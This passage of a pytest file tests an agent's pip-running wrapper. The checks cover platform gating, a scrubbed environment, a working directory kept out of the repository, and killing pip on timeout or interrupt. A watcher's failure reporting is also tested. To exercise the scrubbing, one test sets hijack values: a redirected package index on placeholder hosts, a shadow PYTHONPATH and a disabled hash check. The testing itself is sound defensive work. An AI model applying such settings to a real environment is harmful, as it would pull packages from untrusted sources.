def popen(monkeypatch):
    _Popen.started, _Popen.plan = [], "ok out"
    monkeypatch.setattr(AG.subprocess, "Popen", _Popen)
    return _Popen


def test_run_pip_runs_only_on_the_mac_with_a_clean_environment(monkeypatch, popen):
    argv = [sys.executable, *FLAGS, "req.txt"]
    for plat in ("win32", "linux"):
        rc, text = AG.run_pip(argv, 5.0, platform=plat)
        assert rc is None and text.startswith("REFUSED") and popen.started == []
    for k, v in (("PIP_INDEX_URL", "https://elsewhere.example/simple"), ("PIP_EXTRA_INDEX_URL", "https://x.example"),
                 ("pip_find_links", "/tmp/w"), ("PIP_CONFIG_FILE", "/tmp/pip.conf"), ("PIP_REQUIRE_HASHES", "0"),
                 ("PYTHONPATH", "/tmp/shadow"), ("PYTHONHOME", "/tmp/home"), ("PYTHONUSERBASE", "/tmp/user")):
        monkeypatch.setenv(k, v)
    pids: list[int] = []
    rc, text = AG.run_pip(argv, 5.0, cwd="the-agents-tmp", on_start=pids.append, platform="darwin")
    assert rc == 0 and text == "ok out" and len(popen.started) == 1
    s = popen.started[0]
    assert s["argv"] == argv and s["stdin"] == subprocess.DEVNULL and s["popen"].waits == 1
    assert pids == [31337]                                          # n-1: pip's own pid, given as it starts
    assert s["cwd"] == "the-agents-tmp"                             # m-1: never the repository
    env = s["env"]
    assert [k for k in env if k.upper().startswith("PIP_")] == ["PIP_CONFIG_FILE"] and env["PIP_CONFIG_FILE"] == os.devnull
    assert not [k for k in env if k.upper().startswith("PYTHON")]   # m-1
    assert env.get("PATH") == os.environ.get("PATH")


def test_run_pip_names_a_time_out_and_stops_pip(popen):
    popen.plan = subprocess.TimeoutExpired
    rc, text = AG.run_pip(["pip"], 7.0, platform="darwin")
    assert rc is None and "timed out after 7 s" in text and popen.started[0]["popen"].killed


def test_run_pip_stops_pip_when_the_agent_is_interrupted(popen):
    popen.plan = KeyboardInterrupt
    with pytest.raises(KeyboardInterrupt):
        AG.run_pip(["pip"], 7.0, platform="darwin")
    assert popen.started[0]["popen"].killed


def test_the_agents_defaults_are_pip_and_importlib_metadata(tmp_path):
    import importlib.metadata
    a = AG.Agent(repo=tmp_path, runs=tmp_path / "runs", state=tmp_path / "state", say=lambda s: None)
    assert a.installer is AG.run_pip and a.version_of is AG.installed_version
    assert AG.installed_version("pip") == importlib.metadata.version("pip")
    assert AG.installed_version("no-such-distribution-q269") is None


# ------------------------------------------------------------------------------------------------ the watch

def test_the_watch_reports_a_packages_failure_once_and_again_after_a_clear(world):
    world.assign([])
    state = world.tmp / "watch" / "mac-watch.json"
    fp = MW.FakePip({}, mode="mismatch")
    a, _ = agent(world, fp)
    assert a.wake() == AG.OK                                        # nothing assigned: idle, the failure in packages
    events, line = WA.check(world.pc, state)
    pk = [k for k, _ in events if k.startswith("packages|failed|")]
    assert len(pk) == 1 and "hash mismatch" in line and world.status()["state"] == "idle", line
    a, _ = agent(world, fp)
    a.wake()
    events, _ = WA.check(world.pc, state)
    assert not [k for k, _ in events if k.startswith("packages|")]   # once
    fp.mode = "ok"
    a, _ = agent(world, fp)
    a.wake()
    events, _ = WA.check(world.pc, state)
    assert events == [] and world.status()["packages"]["state"] == "installed"
    fp.installed.clear()
    fp.mode = "timeout"
    a, _ = agent(world, fp)
    a.wake()
    events, _ = WA.check(world.pc, state)
    assert [k for k, _ in events if k.startswith("packages|failed|")]   # a later failure is new
